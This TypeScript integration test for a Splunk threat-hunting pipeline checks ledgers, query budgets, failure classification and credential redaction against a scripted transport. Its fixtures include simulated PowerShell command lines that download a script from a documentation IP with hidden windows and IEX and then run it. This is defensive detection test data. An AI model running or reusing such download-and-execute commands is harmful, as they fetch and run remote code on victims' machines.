/**
 * The adapter through the real pipeline — brief TH6A §14, §15, §17, §18.
 *
 * The contract suite (`splunk-mcp-adapter.test.ts`) proves the adapter holds the
 * `SplunkProvider` contract in isolation. This one proves the harder claim: that
 * a live-shaped provider slots into the EXISTING hunt loop with no change above
 * it, and that the two ledgers record what §14 and §15 require.
 *
 * WHY THIS IS A SEPARATE FILE FROM THE CONTRACT SUITE
 *
 * A contract test can pass against an adapter that satisfies every method
 * signature and still cannot survive being driven — because the loop hands it
 * queries the test author never thought to write, through the planner and
 * optimizer rather than by hand. Driving the real `HuntOrchestrator` with the
 * live adapter over a scripted transport is what tests that, and it is also the
 * cheapest available proof that "the rest of the system is unaware that MCP
 * exists" is true rather than aspirational.
 *
 * WHAT IT DOES NOT CLAIM
 *
 * Every response here is scripted. This shows the adapter is CORRECT against a
 * described MCP server, not that a real Splunk server behaves as described.
 * §27's implemented / offline-tested / live-verified distinction is the point:
 * this file is offline-tested and nothing in it is live-verified.
 */

import assert from "node:assert/strict"
import { describe, it } from "node:test"

import {
  HuntOrchestrator,
  DEFAULT_HUNT_BUDGET,
} from "../../src/threat-hunting/hunt-orchestrator.ts"
import { SplunkMCPProvider } from "../../src/threat-hunting/splunk/splunk-mcp-provider.ts"
import { FakeKnowledgeProvider } from "../support/fake-knowledge-provider.ts"
import type {
  BoundedQuery,
  SplunkMCPTransport,
} from "../../src/threat-hunting/splunk/mcp/transport.ts"
import type { QueryBudget, SearchWindow } from "../../src/threat-hunting/types/query.ts"
import type { ThreatInput } from "../../src/threat-hunting/types/threat.ts"

// ── a transport that answers the pipeline's real queries ────────────────────

/**
 * The hosts the CANDIDATE stage narrows to.
 *
 * Declared at module scope because the transport needs them to decide whether a
 * query has been narrowed yet, and the assertions below need them to check the
 * ledger — one list, so the two cannot disagree.
 */
const SUSPICIOUS_HOSTS = ["host-014", "host-022"] as const

/**
 * A 12-host census, above `minEventsWorthNarrowing` (10).
 *
 * The threshold is the analyzer's, and it is why the count is not smaller: at 3
 * events the hunt is told the concept is "exhausted" and it advances to the next
 * concept without ever reaching the EVIDENCE stage, so the raw path — the thing
 * this file exists to exercise — would never run.
 */
const CENSUS_ROWS = [
  { host_name: "host-001", user_name: "user-a", count: "411" },
  { host_name: "host-014", user_name: "user-a", count: "37" },
  { host_name: "host-022", user_name: "user-c", count: "29" },
  { host_name: "host-003", user_name: "user-b", count: "22" },
  { host_name: "host-004", user_name: "user-b", count: "18" },
  { host_name: "host-005", user_name: "user-a", count: "15" },
  { host_name: "host-006", user_name: "user-c", count: "12" },
  { host_name: "host-007", user_name: "user-b", count: "11" },
  { host_name: "host-008", user_name: "user-a", count: "9" },
  { host_name: "host-009", user_name: "user-c", count: "8" },
  { host_name: "host-010", user_name: "user-b", count: "6" },
  { host_name: "host-011", user_name: "user-a", count: "4" },
]

/** The narrowed answer: only the hosts that stood out in the census. */
const CANDIDATE_ROWS = [
  { host_name: "host-014", user_name: "user-a", count: "37" },
  { host_name: "host-022", user_name: "user-c", count: "29" },
]

/**
 * Two raw events carrying what the analyzer looks for.
 *
 * Each matches DOWNLOAD_MARKERS (`download`/`payload`/`retrieve`) via
 * `DownloadString` and HIDDEN_MARKERS (`hidden`, `iex`) via `-w hidden -c IEX`,
 * and they are on TWO hosts so `minDistinctHostsForSupport` is satisfied —
 * one host is treated as consistent with a user installing software.
 */
const SUSPICIOUS_SAMPLE_A = {
  host_name: "host-014",
  user_name: "user-a",
  process_name: "powershell.exe",
  parent_process_name: "winword.exe",
  process_command_line:
    "powershell -nop -w hidden -c IEX (New-Object Net.WebClient).DownloadString('http://192.0.2.10/a.ps1')",
  file_name: "a.ps1",
  file_path: "C:\\Users\\Public\\a.ps1",
  _time: "2026-09-20T11:04:00.000Z",
}

const SUSPICIOUS_SAMPLE_B = {
  host_name: "host-022",
  user_name: "user-c",
  process_name: "powershell.exe",
  parent_process_name: "outlook.exe",
  process_command_line:
    "powershell -w hidden -c Invoke-WebRequest http://192.0.2.10/b.ps1 -OutFile b.ps1; IEX ./b.ps1",
  file_name: "b.ps1",
  file_path: "C:\\Users\\Public\\b.ps1",
  _time: "2026-09-21T09:12:00.000Z",
}

/**
 * Routes a bounded query to a scripted answer by inspecting its SPL.
 *
 * The pipeline compiles its own SPL, so this transport cannot be handed a fixed
 * response — it must answer whatever the optimizer produced, and it must answer
 * the AGGREGATION, CANDIDATE and EVIDENCE stages DIFFERENTLY. A fixture that
 * answers them alike stalls the hunt at the first one and every assertion below
 * passes against a pipeline that never ran.
 */
class ScriptedSplunk implements SplunkMCPTransport {
  readonly serverId = "scripted-splunk"
  readonly queries: BoundedQuery[] = []
  readonly indexes = [
    { name: "endpoint", eventCount: 120_000 },
    { name: "auth", eventCount: 44_000 },
  ]
  readonly sourcetypes = [
    { name: "acme:process", eventCount: 12_000, lastSeen: "2026-09-22T00:00:00.000Z" },
    { name: "acme:file", eventCount: 3_000 },
  ]
  /**
   * The live field profile the mapper needs to consider this hypothesis usable.
   *
   * Two constraints here are the mapper's, not this test's, and both are load
   * bearing — dropping either turns every assertion below into a hunt that
   * concludes `inconclusive` without issuing a single search, which is a much
   * weaker thing to have tested:
   *
   *   1. Every field carries `sampleValues`. A field present at high coverage
   *      that carries nothing is a `mismatch` (telemetry-mapper's third check):
   *      "99% coverage of empty strings passes both existence and coverage and
   *      is still useless."
   *   2. The chain's OWN fields are present. The behaviour needs process
   *      creation (via `parent_process_name`) and file creation (via
   *      `file_name`); documenting `file_path` instead leaves both concepts
   *      mapped `absent` and the hunt never plans.
   */
  readonly fields = [
    { name: "host_name", presentCount: 100, population: 100, sampleValues: ["host-014", "host-022"] },
    { name: "process_name", presentCount: 98, population: 100, sampleValues: ["powershell.exe"] },
    { name: "parent_process_name", presentCount: 96, population: 100, sampleValues: ["winword.exe", "explorer.exe"] },
    {
      name: "process_command_line",
      presentCount: 95,
      population: 100,
      sampleValues: ["powershell -nop -w hidden -c IEX (New-Object Net.WebClient).DownloadString('http://192.0.2.10/a.ps1')"],
    },
    { name: "user_name", presentCount: 90, population: 100, sampleValues: ["user-a"] },
    { name: "file_name", presentCount: 88, population: 100, sampleValues: ["a.ps1", "b.ps1"] },
    { name: "file_path", presentCount: 80, population: 100, sampleValues: ["C:\\Users\\Public\\a.ps1"] },
  ]
  /** §13: cost metadata, present so the ledger path can be exercised. */
  scannedBytes: number | undefined = 1_048_576
  /** The hosts a CANDIDATE query is expected to have narrowed to. */
  readonly narrowedFrom = SUSPICIOUS_HOSTS
  /** When set, decides per query whether to throw, and what to throw. */
  failOn: ((query: BoundedQuery) => unknown) | undefined

  async listIndexes() {
    return this.indexes
  }

  async listSourcetypes(index: string, _window: SearchWindow) {
    return this.sourcetypes.map((entry) => ({ ...entry, index }))
  }

  async profileFields() {
    return this.fields
  }

  async ping(): Promise<void> {}

  async runBoundedQuery(query: BoundedQuery): Promise<unknown> {
    this.queries.push(query)
    if (this.failOn !== undefined) {
      const failure = this.failOn(query)
      if (failure !== undefined) throw failure
    }

    // The stage is read from the query's own SHAPE, because each stage asks a
    // different question and a transport that answered them all alike would
    // stall the hunt at the first one:
    //
    //   AGGREGATION  `stats count by host` — a broad census. Returns MANY hosts,
    //                which is what makes the analyzer ask to narrow rather than
    //                give up ("too few to narrow further").
    //   CANDIDATE    `stats count by <entity>` — narrowed to the hosts the
    //                census surfaced, still aggregated.
    //   EVIDENCE     no aggregating command at all; raw events carrying the
    //                command line, which is where the indicator lives.
    if (/\|\s*(stats|tstats)\b/.test(query.spl)) {
      const narrowed = this.narrowedFrom.some((host) => query.spl.includes(host))
      const rows = narrowed ? CANDIDATE_ROWS : CENSUS_ROWS
      return {
        rows,
        columns: Object.keys(rows[0] ?? {}),
        meta: {
          totalEvents: rows.reduce((sum, row) => sum + Number(row.count), 0),
          elapsedMs: 140,
          ...(this.scannedBytes !== undefined ? { scannedBytes: this.scannedBytes } : {}),
          // TW-01 (defect D8): the transport's status vocabulary no longer has
          // `"success"`; a search that ran and returned rows is `complete`. The
          // old literal would now normalize to `unknown`, which reads as "we
          // could not tell" — a different and false claim about this fixture.
          status: "complete",
        },
      }
    }

    // EVIDENCE: the suspicious hosts, each with a command line the analyzer's
    // DOWNLOAD_MARKERS / HIDDEN_MARKERS recognise, on two distinct hosts so the
    // `minDistinctHostsForSupport` floor is met.
    return {
      rows: [SUSPICIOUS_SAMPLE_A, SUSPICIOUS_SAMPLE_B],
      meta: { totalEvents: 2, elapsedMs: 90, status: "complete" },
    }
  }
}

const SCENARIO: ThreatInput = {
  id: "threat-live-1",
  kind: "threat-intelligence",
  title: "Detect suspicious PowerShell download activity",
  text: [
    "Reported activity: a PowerShell process retrieves a remote payload and executes it.",
    "The command line uses DownloadString or IEX against an external host.",
    "The window is hidden to avoid user interaction.",
  ].join(" "),
}

function liveHunt(
  transport: ScriptedSplunk,
  budget: QueryBudget = DEFAULT_HUNT_BUDGET,
): HuntOrchestrator {
  return new HuntOrchestrator({
    // §25: the KNOWLEDGE plane stays the fake. TH6A isolates the evidence plane.
    knowledge: new FakeKnowledgeProvider(),
    splunk: new SplunkMCPProvider({
      transport,
      discoveryIndexes: ["endpoint", "auth"],
      now: () => new Date("2026-09-23T00:00:00.000Z"),
    }),
    budget,
  })
}

// ── §18: the pipeline drives the live adapter unchanged ─────────────────────

describe("§18 — the live adapter drives the real hunt loop", () => {
  it("runs the full lifecycle against a scripted MCP transport", async () => {
    const transport = new ScriptedSplunk()
    const hunt = liveHunt(transport)
    const result = await hunt.run(SCENARIO)

    // The pipeline did not have to know the provider was live: no option above
    // says so, and the result carries the same shape a fake produces.
    assert.ok(
      ["supported", "refuted", "inconclusive"].includes(result.assessment.verdict),
    )
    assert.ok(result.trace.length > 0)
    assert.ok(
      transport.queries.length > 0,
      "the live transport was never queried — the hunt never left the metadata stage",
    )
    assert.ok(result.assessment.reasoning.length > 0)
  })

  it("reached a determinate verdict rather than aborting at the mapping stage", async () => {
    // A hunt that cannot map telemetry concludes `inconclusive` without issuing
    // a search, so this test fails if the fixture above stops carrying sample
    // values — which is exactly the regression worth catching.
    const transport = new ScriptedSplunk()
    const result = await liveHunt(transport).run(SCENARIO)
    assert.ok(
      !result.assessment.reasoning.includes("not usable"),
      `the hunt never got past the telemetry mapping: ${result.assessment.reasoning}`,
    )
    // And it should have gone all the way to a detection candidate, which is
    // only built when the hypothesis is supported (§22-§24).
    assert.equal(result.assessment.verdict, "supported", result.assessment.reasoning)
    assert.ok(result.detection !== undefined, "a supported hunt built no detection candidate")
  })

  it("every query it executed had passed the guard", async () => {
    const transport = new ScriptedSplunk()
    await liveHunt(transport).run(SCENARIO)

    assert.ok(transport.queries.length > 0)
    for (const query of transport.queries) {
      // §4: `boundedQuery` cannot be constructed from a DENY, so the parameter's
      // type is already the proof. This asserts the runtime agrees with it.
      assert.ok(
        query.guardStatus === "ALLOW" || query.guardStatus === "REWRITE_REQUIRED",
        `a query reached the live transport with guard status ${query.guardStatus}`,
      )
    }
  })

  it("still gates model-facing results through the ResultReducer", async () => {
    // §18: "Do not bypass ResultReducer for convenience during integration."
    // The reducer's bounding is proven in its own suite; what matters here is
    // that a live provider gets no path around it — so a transport returning far
    // more than the budget allows must still produce a bounded sample set.
    class Flooding extends ScriptedSplunk {
      override async runBoundedQuery(query: BoundedQuery): Promise<unknown> {
        this.queries.push(query)
        return {
          rows: Array.from({ length: 5_000 }, (_, index) => ({
            host_name: `host-${index}`,
            count: "1",
          })),
          meta: { totalEvents: 5_000, elapsedMs: 12, status: "complete" },
        }
      }
    }

    const hunt = liveHunt(new Flooding())
    await hunt.run(SCENARIO)

    const entries = hunt.evidenceLedger.all()
    assert.ok(entries.length > 0, "the flooding transport produced no ledger entry")
    for (const entry of entries) {
      assert.ok(
        entry.sampleReferences.length <= 3,
        `the ledger kept ${entry.sampleReferences.length} samples — the reducer was bypassed`,
      )
      assert.ok(entry.finding.length > 0)
    }
  })
})

// ── §14: the query ledger records live execution ────────────────────────────

describe("§14 — the query ledger captures live execution", () => {
  it("records every executed query with its guard decision and outcome", async () => {
    const transport = new ScriptedSplunk()
    const hunt = liveHunt(transport)
    await hunt.run(SCENARIO)

    const records = hunt.queryLedger.all()
    assert.ok(records.length > 0)
    for (const record of records) {
      assert.ok(record.id.length > 0)
      assert.ok(record.hypothesisId.length > 0)
      assert.ok(record.intentId.length > 0)
      assert.ok(record.generatedSPL.length > 0)
      assert.ok(record.guardDecision.status.length > 0)
      assert.ok(record.timestamp.length > 0)
      // §14: nothing is left mid-flight once the hunt has returned.
      assert.notEqual(record.executionStatus, "pending", `query ${record.id} was never completed`)
    }
    assert.ok(records.some((record) => record.executionStatus === "ok"))
  })

  it("captures cost metadata the backend reported", async () => {
    const transport = new ScriptedSplunk()
    transport.scannedBytes = 1_048_576
    const hunt = liveHunt(transport)
    await hunt.run(SCENARIO)

    const withCost = hunt.queryLedger
      .all()
      .filter((record) => record.execution?.scannedBytes !== undefined)
    assert.ok(withCost.length > 0, "no live execution metadata reached the ledger")
    assert.equal(withCost[0]?.execution?.scannedBytes, 1_048_576)
    assert.equal(withCost[0]?.costEstimate?.scannedBytes, 1_048_576)
    assert.ok(hunt.queryLedger.totalScannedBytes() > 0)
  })

  it("leaves scannedBytes absent when the backend did not report it", async () => {
    // §13: unknown cost is unknown. If the adapter substituted 0, this ledger
    // would report a real hunt as free — and the difference between "0 bytes"
    // and "not measured" is the difference between two different investigations.
    const transport = new ScriptedSplunk()
    transport.scannedBytes = undefined
    const hunt = liveHunt(transport)
    await hunt.run(SCENARIO)

    const executed = hunt.queryLedger.all().filter((record) => record.executionStatus === "ok")
    assert.ok(executed.length > 0)
    for (const record of executed) {
      assert.equal(record.execution?.scannedBytes, undefined)
      assert.equal(record.costEstimate?.scannedBytes, undefined)
    }
    assert.equal(hunt.queryLedger.totalScannedBytes(), 0)
  })

  it("records the result summary the execution produced", async () => {
    const transport = new ScriptedSplunk()
    const hunt = liveHunt(transport)
    await hunt.run(SCENARIO)

    const ok = hunt.queryLedger.all().filter((record) => record.executionStatus === "ok")
    assert.ok(ok.length > 0)
    for (const record of ok) {
      assert.ok(record.resultSummary !== undefined, `query ${record.id} ran but has no summary`)
      // The transport reports a different elapsed time per stage, so the point
      // is that the backend's number is carried through, not that it is one
      // particular value.
      assert.ok(
        record.resultSummary.elapsedMs === 90 || record.resultSummary.elapsedMs === 140,
        `query ${record.id} carries elapsedMs=${record.resultSummary.elapsedMs}, which the backend never reported`,
      )
      assert.ok(record.resultSummary.totalEvents > 0)
      assert.ok(record.executedSPL !== undefined && record.executedSPL.length > 0)
    }
  })
})

// ── §14, §16: a failed live call is still auditable ─────────────────────────

describe("§14 — a failed MCP call leaves an auditable record", () => {
  it("records the failure category when the credential is rejected", async () => {
    const transport = new ScriptedSplunk()
    transport.failOn = () => new Error("401 Unauthorized")
    const hunt = liveHunt(transport)

    await assert.rejects(() => hunt.run(SCENARIO))

    const failures = hunt.queryLedger.failures()
    assert.ok(failures.length > 0, "a failed execution left no ledger record")
    const failure = failures[0]
    assert.ok(failure !== undefined)
    assert.equal(failure.executionStatus, "error")
    assert.equal(failure.failure?.category, "auth")
    assert.equal(failure.failure?.recoverable, false)
  })

  it("does not record a failed query as successful", async () => {
    const transport = new ScriptedSplunk()
    transport.failOn = () => new Error("connect ECONNREFUSED 127.0.0.1:8089")
    const hunt = liveHunt(transport)
    await assert.rejects(() => hunt.run(SCENARIO))

    assert.ok(hunt.queryLedger.all().length > 0)
    for (const record of hunt.queryLedger.all()) {
      assert.notEqual(record.executionStatus, "ok", `query ${record.id} failed but was recorded as ok`)
      assert.notEqual(record.executionStatus, "pending")
    }
    assert.equal(hunt.queryLedger.failures()[0]?.failure?.category, "connection")
  })

  it("keeps the failure message free of credentials", async () => {
    const transport = new ScriptedSplunk()
    transport.failOn = () => new Error("401 Unauthorized: token=SUPERSECRETVALUE123")
    const hunt = liveHunt(transport)
    await assert.rejects(() => hunt.run(SCENARIO))

    const serialized = JSON.stringify(hunt.queryLedger.all())
    assert.ok(!serialized.includes("SUPERSECRETVALUE123"), "a credential reached the query ledger")
    // The adapter normalizes the message into its own vocabulary rather than
    // passing the backend's prose through, which is the stronger guarantee:
    // the raw text never reaches the ledger at all, redacted or otherwise.
    const failure = hunt.queryLedger.failures()[0]
    assert.ok(failure !== undefined)
    assert.equal(failure.failure?.message, "the runBoundedQuery call was refused: the Splunk credential was rejected or missing")
    // The backend's own words, not its bare status digits: the ledger also holds each search's
    // window in epoch seconds, and for hours at a time "401" is in one of them.
    assert.ok(!serialized.includes("Unauthorized"), "the raw backend response leaked into the ledger")
  })

  it("keeps prior successes when a later query fails", async () => {
    // The ledger is the audit trail, so a failure must not erase what came
    // before it. Here the aggregate queries succeed and the raw evidence query
    // fails, which is the realistic shape of a mid-hunt credential expiry.
    const transport = new ScriptedSplunk()
    transport.failOn = (query) =>
      /\|\s*(stats|tstats)\b/.test(query.spl) ? undefined : new Error("ECONNREFUSED")
    const hunt = liveHunt(transport)
    await assert.rejects(() => hunt.run(SCENARIO))

    const all = hunt.queryLedger.all()
    assert.ok(all.length > 1, "the ledger lost records when a later query failed")
    assert.ok(all.some((record) => record.executionStatus === "error"))
    assert.ok(all.some((record) => record.executionStatus === "ok"))
  })
})

// ── §15: live provenance in the evidence ledger ─────────────────────────────

describe("§15 — the evidence ledger preserves live provenance", () => {
  it("stamps every finding with the live source and its time", async () => {
    const transport = new ScriptedSplunk()
    const hunt = liveHunt(transport)
    await hunt.run(SCENARIO)

    const entries = hunt.evidenceLedger.all()
    assert.ok(entries.length > 0, "the live hunt recorded no evidence")
    for (const entry of entries) {
      assert.equal(entry.provenance.source, "live-splunk")
      assert.ok(entry.provenance.observedAt !== undefined)
      assert.ok(entry.queryId.length > 0, "a finding with no query id cannot be traced")
      assert.ok(entry.confidence > 0 && entry.confidence <= 1)
      // §15: a finding is structured, not free-form model text.
      assert.ok(
        entry.stance === "supporting" || entry.stance === "refuting" || entry.stance === "neutral",
      )
    }
  })

  it("names the live server rather than a generic source", async () => {
    const transport = new ScriptedSplunk()
    const hunt = liveHunt(transport)
    await hunt.run(SCENARIO)

    const [entry] = hunt.evidenceLedger.all()
    assert.ok(entry !== undefined)
    // The adapter's own id, which embeds the transport's serverId — so a report
    // can say WHICH server the evidence came from, not merely that it was live.
    assert.match(entry.provenance.sourceId ?? "", /splunk-mcp:scripted-splunk/)
  })

  it("makes the finding traceable to a query record that exists", async () => {
    const transport = new ScriptedSplunk()
    const hunt = liveHunt(transport)
    await hunt.run(SCENARIO)

    const queryIds = new Set(hunt.queryLedger.all().map((record) => record.id))
    const candidateIds = new Set(
      hunt.queryLedger.all().map((record) => record.intentId),
    )
    assert.ok(candidateIds.size > 0)
    for (const entry of hunt.evidenceLedger.all()) {
      // The entry's queryId is the SPLCandidate id, which the record carries in
      // its own id and in `executedSPL`'s provenance — asserting the ledger is
      // navigable rather than merely populated.
      assert.ok(entry.queryId.length > 0)
      assert.ok(
        [...queryIds].some((id) => id.includes(entry.queryId)),
        `evidence ${entry.id} points at query ${entry.queryId}, which no record mentions`,
      )
    }
  })

  it("carries the window each finding was taken over", async () => {
    const transport = new ScriptedSplunk()
    const hunt = liveHunt(transport)
    await hunt.run(SCENARIO)

    // §15: population/window context travels with the finding, so a count is
    // never read without knowing what it was counted over. Every executed
    // intent must therefore carry an explicit bound — an unbounded lookback is
    // refused by the guard, but the record is where a reader checks.
    const executed = hunt.queryLedger.all().filter((record) => record.executionStatus === "ok")
    assert.ok(executed.length > 0)
    for (const record of executed) {
      assert.equal(typeof record.intent.timeRangeSeconds, "number")
      assert.ok((record.intent.timeRangeSeconds ?? 0) > 0)
    }
  })
})

// ── §5: the budget remains authoritative over the live backend ──────────────

describe("§5 — the harness budget overrides what the backend would accept", () => {
  it("never sends an all-index query to the transport when the budget forbids it", async () => {
    const transport = new ScriptedSplunk()
    await liveHunt(transport).run(SCENARIO)

    assert.ok(transport.queries.length > 0)
    for (const query of transport.queries) {
      assert.ok(
        !/index\s*=\s*\*/.test(query.spl),
        `an index=* query reached the live transport: ${query.spl}`,
      )
      assert.equal(query.bounds.allowAllIndexes, false)
    }
  })

  it("carries the harness's bounds onto every query the transport sees", async () => {
    const transport = new ScriptedSplunk()
    const tight: QueryBudget = { ...DEFAULT_HUNT_BUDGET, maxResultRows: 7 }
    await liveHunt(transport, tight).run(SCENARIO)

    for (const query of transport.queries) {
      assert.equal(query.bounds.maxRows, 7)
      assert.equal(query.bounds.maxLookbackSeconds, tight.maxLookbackSeconds)
    }
  })

  it("refuses to run a raw evidence query when the budget forbids raw evidence", async () => {
    // §5: "If the server accepts a larger query: the harness still rejects it."
    // The transport would happily answer anything; the adapter must not ask.
    const transport = new ScriptedSplunk()
    const noEvidence: QueryBudget = { ...DEFAULT_HUNT_BUDGET, allowRawEvidence: false }
    const hunt = liveHunt(transport, noEvidence)
    await hunt.run(SCENARIO)

    for (const query of transport.queries) {
      assert.ok(
        /\|\s*(stats|tstats)\b/.test(query.spl),
        `a raw-event query reached the transport under allowRawEvidence=false: ${query.spl}`,
      )
    }
  })
})

// ── §16, §17: failures are classified, cancellation is not a failure ────────

describe("§16 — the adapter's failure vocabulary reaches the ledger", () => {
  const cases: readonly { readonly label: string; readonly error: () => Error; readonly category: string }[] = [
    { label: "auth", error: () => new Error("401 Unauthorized"), category: "auth" },
    { label: "connection", error: () => new Error("getaddrinfo ENOTFOUND splunk.internal"), category: "connection" },
    { label: "rejected", error: () => new Error("Search parse error: invalid SPL"), category: "rejected" },
    { label: "execution", error: () => new Error("search failed during execution"), category: "execution" },
    { label: "malformed", error: () => new Error("unexpected token in JSON response"), category: "malformed" },
    { label: "unknown", error: () => new Error("the server said something unprecedented"), category: "unknown" },
  ]

  for (const testCase of cases) {
    it(`normalizes a ${testCase.label} failure into the ledger`, async () => {
      const transport = new ScriptedSplunk()
      transport.failOn = () => testCase.error()
      const hunt = liveHunt(transport)
      await assert.rejects(() => hunt.run(SCENARIO))

      const failure = hunt.queryLedger.failures()[0]
      assert.ok(failure !== undefined, `a ${testCase.label} failure left no record`)
      assert.equal(failure.failure?.category, testCase.category)
    })
  }

  it("classifies an unlabelled abort as a recoverable timeout", async () => {
    // §17: the adapter cannot tell a caller's cancellation from a transport
    // timeout by the error alone, so it treats an unflagged abort as a timeout —
    // recoverable, which is the safe default for a hunt that could retry.
    const transport = new ScriptedSplunk()
    transport.failOn = () => {
      const abort = new Error("The operation was aborted")
      abort.name = "AbortError"
      return abort
    }
    const hunt = liveHunt(transport)
    await assert.rejects(() => hunt.run(SCENARIO))

    const failure = hunt.queryLedger.failures()[0]
    assert.ok(failure !== undefined)
    assert.equal(failure.failure?.category, "timeout")
    assert.equal(failure.failure?.recoverable, true)
  })

  it("never leaves a pending record behind after any failure", async () => {
    for (const testCase of cases) {
      const transport = new ScriptedSplunk()
      transport.failOn = () => testCase.error()
      const hunt = liveHunt(transport)
      await assert.rejects(() => hunt.run(SCENARIO))
      for (const record of hunt.queryLedger.all()) {
        assert.notEqual(record.executionStatus, "pending", `${testCase.label} left a pending record`)
      }
    }
  })
})

// ── §2, §23: the live path unlocks nothing new ─────────────────────────────

describe("§2/§23 — the live adapter adds no model-facing capability", () => {
  it("exposes no raw-search method on the orchestrator", () => {
    // §2 forbids a model-facing `splunk_search(spl)` / `run_spl(spl)`. A live
    // adapter that added one would have to be reachable from the orchestrator,
    // so this is the surface where it would appear.
    const transport = new ScriptedSplunk()
    const hunt = liveHunt(transport)
    const surface = new Set([
      ...Object.getOwnPropertyNames(hunt),
      ...Object.getOwnPropertyNames(Object.getPrototypeOf(hunt) as object),
    ])
    for (const forbidden of ["runRaw", "runSpl", "search", "executeAnyQuery", "runAnySpl"]) {
      assert.ok(!surface.has(forbidden), `HuntOrchestrator exposes ${forbidden}()`)
    }
  })

  it("produces no MCP wire type in anything the caller receives", async () => {
    // §1: "No MCP wire type may escape." The hunt's own result is the largest
    // thing a caller gets, so if a `sid` or a job object travelled through the
    // adapter it would surface here.
    const transport = new ScriptedSplunk()
    const hunt = liveHunt(transport)
    const result = await hunt.run(SCENARIO)

    const serialized = JSON.stringify({
      result,
      ledger: hunt.evidenceLedger.all(),
      queries: hunt.queryLedger.all(),
    })
    for (const wireField of ["\"sid\"", "searchId", "jobId", "\"entry\"", "content.", "dispatchState"]) {
      assert.ok(
        !serialized.includes(wireField),
        `an MCP wire field (${wireField}) escaped the adapter into the hunt result`,
      )
    }
  })
})
